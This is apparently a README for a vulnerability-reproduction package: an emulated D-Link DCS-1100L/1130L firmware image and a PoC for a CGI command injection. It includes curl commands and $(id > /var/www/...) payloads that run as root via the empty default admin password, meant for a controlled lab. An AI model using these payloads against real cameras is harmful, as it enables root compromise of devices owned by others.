# D-Link DCS-1100L / DCS-1130L 1.08.8707 —— 完整固件镜像 + CVE-2026-156591 复现交付

本目录是交付根目录。包含一个原厂 rootfs 的固件拟真镜像（`role=firmware`，rootfs-userspace /
qemu-user，跑原厂 `/sbin/lighttpd` 与 `/var/www` CGI）和 CVE-2026-156591（shell-CGI eval 命令注入）
的复现三件套（PoC / PCAP / 报告）。

- 交付契约：`MANIFEST.json`（镜像 digest、固件溯源、checks/verification、tar_sha256/tar_bytes、CVE 条目）
- 固件镜像说明：`FIRMWARE.md`（来源、rootfs 改动集、仿真方式、已知偏差、验证方式）
- 漏洞报告：`REPORT-CVE-2026-156591.md`
- PoC：`poc/cve-2026-156591.py`
- 证据：`evidence/CVE-2026-156591.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 文档：`docs/`

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-156591 | PASS | 148 | evidence/CVE-2026-156591.pcap | poc/cve-2026-156591.py | REPORT-CVE-2026-156591.md | CVE-2026-156591 reproduced on D-Link DCS-1100L/DCS-1130L 1.08.8707 firmware image: with the factory admin account (admin:<empty>, HTTP Basic) GET /cgi/logout.cgi?x=$(id > /var/www/mark_RV-d233acf59fb2ae81ee0f3d27) and POST /config/httpport.cgi body x=$(id > /var/www/post_RV-d233acf59fb2ae81ee0f3d27) executed as root (GET /mark_RV-d233acf59fb2ae81ee0f3d27 and /post_RV-d233acf59fb2ae81ee0f3d27 return 'uid=0 gid=0 groups=0'); without credentials both endpoints return 401 and create no marker |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 导入镜像

```bash
# 1) 校验交付的 tar（校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准）
sha256sum *.tar
python3 -c "import json;m=json.load(open('MANIFEST.json'));i=m['images'][0];print(i['tar_sha256'], i['tar_bytes'], i['digest'])"

# 2) 导入
docker load -i *.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.08.8707$' | head -1)
echo "$IMG"
docker image inspect --format '{{.Id}}' "$IMG"   # 应等于 MANIFEST 的 digest
```

## 启动与访问

```bash
docker run -dP --name dcs1100-cve "$IMG"
docker port dcs1100-cve 80/tcp        # -P 每次重新分配宿主端口，务必现查
PORT=$(docker port dcs1100-cve 80/tcp | head -1 | sed 's/.*://')
```

启动后 `docker logs dcs1100-cve` 应看到 `path shims: ... entries in /emu/bin`、htdigest 三行、
`/tmp/lighttpd-inc.conf` 内容与 `starting: /sbin/lighttpd -f /etc/lighttpd/lighttpd.conf -m /lib -D`。

一键验证（对照应 401；带 `admin:` 凭据应 200 XML）：

```bash
curl --noproxy '*' -sS -o /dev/null -w 'GET /index.html          -> %{http_code}\n' "http://127.0.0.1:$PORT/index.html"
curl --noproxy '*' -sS -o /dev/null -w 'GET /cgi/logout.cgi (no auth) -> %{http_code}\n' "http://127.0.0.1:$PORT/cgi/logout.cgi"
curl --noproxy '*' -sS -u admin: -o /dev/null -w 'GET /cgi/logout.cgi (admin:) -> %{http_code}\n' "http://127.0.0.1:$PORT/cgi/logout.cgi?x=1"
# 触发（注入命令把结果写入 web 根目录，可经 HTTP 读回）
curl --noproxy '*' -sS -u admin: -o /dev/null "http://127.0.0.1:$PORT/cgi/logout.cgi?x=%24(id%20%3E%20%2Fvar%2Fwww%2Fmark_demo)"
curl --noproxy '*' -sS "http://127.0.0.1:$PORT/mark_demo"; echo    # -> uid=0 gid=0 groups=0
```

完整复现与取证步骤见 `REPORT-CVE-2026-156591.md` §4。

## 默认凭据

- Web 后台：`admin` / 空口令（`etc/db/dbinput.db` 的 `_AdminUser=admin`、`AdminPasswd=""`；
  原厂 `lighttpd.sh` 的 `setupAdmin` 据此生成 `/tmp/lighttpd-htdigest.user`）。
- HTTP Basic 认证（realm `DCS-1100L` 覆盖 `/cgi/` 等，realm `nipca` 覆盖 `/config/`、`/users/`）。
- **弱口令安全声明**：默认口令为空、镜像含已知命令注入漏洞（CVE-2026-156591 复现用途），
  **严禁暴露到公网/不可信网络**，仅限受控实验环境。

## 已知现象

- 原厂 `tdb`/`pibinfo` 在本镜像里因无 PIB/NOR 设备不可用，CGI 的 XML 里版本/型号等字段为空；
  `xmlEncode`、绝对路径 `/bin/date` 等个别原厂 ARM applet 在 x86 ash 下失败（只影响字段/响应头）。
- 原厂其它守护进程（rtspd、recorderd、eventd 等）未启动；镜像只跑原厂 lighttpd + /var/www CGI。
- 无持久化卷：`docker restart`/`docker rm` 后 `/tmp` 清空，配置由 entrypoint 重新生成。

## 目录清洁与复核

交付前已运行 `clean-delivery.sh`：构建材料（`docker/`、`work/`）归档在兄弟目录
`dlink_dcs-1100_1.08.8707_build/`，不在交付目录内。交付目录只保留 `poc/`、`evidence/`、`docs/`、
顶层 `*.md`、已登记的 tar、`MANIFEST.json`。
